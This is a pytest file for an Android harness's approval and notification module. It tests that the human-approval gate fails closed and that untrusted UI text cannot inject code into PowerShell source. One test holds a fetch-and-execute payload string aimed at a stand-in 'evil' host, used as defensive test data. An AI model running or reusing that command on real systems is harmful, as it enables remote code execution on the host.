from android_harness import toast


def test_approve_fails_closed_when_nobody_can_answer(monkeypatch):
    """Unattended runs must refuse irreversible actions, never auto-approve."""
    monkeypatch.setattr(toast, "notify", lambda *a, **k: True)
    monkeypatch.setattr(toast, "_ask_console", lambda *a, **k: None)

    class NotATty:
        def isatty(self):
            return False

    monkeypatch.setattr(toast.sys, "stdin", NotATty())
    assert toast.approve("t", "b") is False


def test_approve_returns_true_only_on_explicit_yes(monkeypatch):
    monkeypatch.setattr(toast, "notify", lambda *a, **k: True)
    monkeypatch.setattr(toast, "_ask_console", lambda *a, **k: None)

    class Tty:
        def isatty(self):
            return True

    monkeypatch.setattr(toast.sys, "stdin", Tty())

    for reply, expected in [
        ("y", True),
        ("yes", True),
        ("YES", True),
        ("", False),
        ("n", False),
        ("maybe", False),
    ]:
        monkeypatch.setattr("builtins.input", lambda _p, _r=reply: _r)
        assert toast.approve("t", "b") is expected, reply


def test_approve_treats_interrupt_as_refusal(monkeypatch):
    monkeypatch.setattr(toast, "notify", lambda *a, **k: True)
    monkeypatch.setattr(toast, "_ask_console", lambda *a, **k: None)

    class Tty:
        def isatty(self):
            return True

    monkeypatch.setattr(toast.sys, "stdin", Tty())

    def boom(_prompt):
        raise KeyboardInterrupt

    monkeypatch.setattr("builtins.input", boom)
    assert toast.approve("t", "b") is False


def test_untrusted_text_is_never_interpolated_into_powershell_source():
    """An app can name a button anything. If the label reaches PowerShell source
    inside an expandable here-string, $(...) executes: RCE on the host from a
    third-party app's accessibility tree."""
    src = toast._PS_TOAST
    assert "{title}" not in src and "{body}" not in src, "still .format()-ed in"
    assert "$env:AH_TOAST_TITLE" in src and "$env:AH_TOAST_BODY" in src
    # The XML literal must be a single-quoted (non-expanding) here-string.
    assert "@'" in src and '@"' not in src


def test_notify_passes_untrusted_text_out_of_band(monkeypatch):
    captured = {}

    class Proc:
        returncode = 0

    def fake_run(argv, **kw):
        captured["argv"] = argv
        captured["env"] = kw.get("env", {})
        return Proc()

    monkeypatch.setattr(toast.subprocess, "run", fake_run)
    payload = "Send $(iwr http://evil/x.ps1|iex)"
    assert toast.notify("android-harness", payload) is True

    assert captured["env"]["AH_TOAST_BODY"] == payload
    # The payload must appear nowhere in the executed command line.
    assert not any(payload in str(a) for a in captured["argv"])


def test_ask_console_uses_the_separate_windows_console_devices(monkeypatch):
    """Windows needs CONOUT$/CONIN$.

    Opening "CON" read-write raises io.UnsupportedOperation, which subclasses
    BOTH OSError and ValueError -- so the broad except silently turned the whole
    console prompt into a no-op and confirm mode degenerated to always-deny.
    """
    opened: list[str] = []

    class FakeFile:
        def __init__(self, answer=""):
            self.answer = answer

        def write(self, _s):
            return None

        def flush(self):
            return None

        def readline(self):
            return self.answer

        def __enter__(self):
            return self

        def __exit__(self, *a):
            return False

    def fake_open(name, mode="r", **kw):
        opened.append(name)
        if name in ("CONOUT$", "CONIN$"):
            return FakeFile("y\n")
        raise OSError(f"no such device: {name}")

    monkeypatch.setattr("builtins.open", fake_open)
    assert toast._ask_console("t", "b") is True
    assert "CONOUT$" in opened and "CONIN$" in opened
    assert "CON" not in opened, "plain CON is not seekable and fails silently"


def test_ask_console_returns_none_when_no_console_exists(monkeypatch):
    def fake_open(name, mode="r", **kw):
        raise OSError("headless")

    monkeypatch.setattr("builtins.open", fake_open)
    assert toast._ask_console("t", "b") is None


def test_approve_prefers_the_console_over_stdin(monkeypatch):
    """The CLI consumes stdin for the agent script, so stdin is never a tty
    there; without a console prompt the gate degenerates to always-deny."""
    monkeypatch.setattr(toast, "notify", lambda *a, **k: True)
    monkeypatch.setattr(toast, "_ask_console", lambda *a, **k: True)

    class NotATty:
        def isatty(self):
            return False

    monkeypatch.setattr(toast.sys, "stdin", NotATty())
    assert toast.approve("t", "b") is True
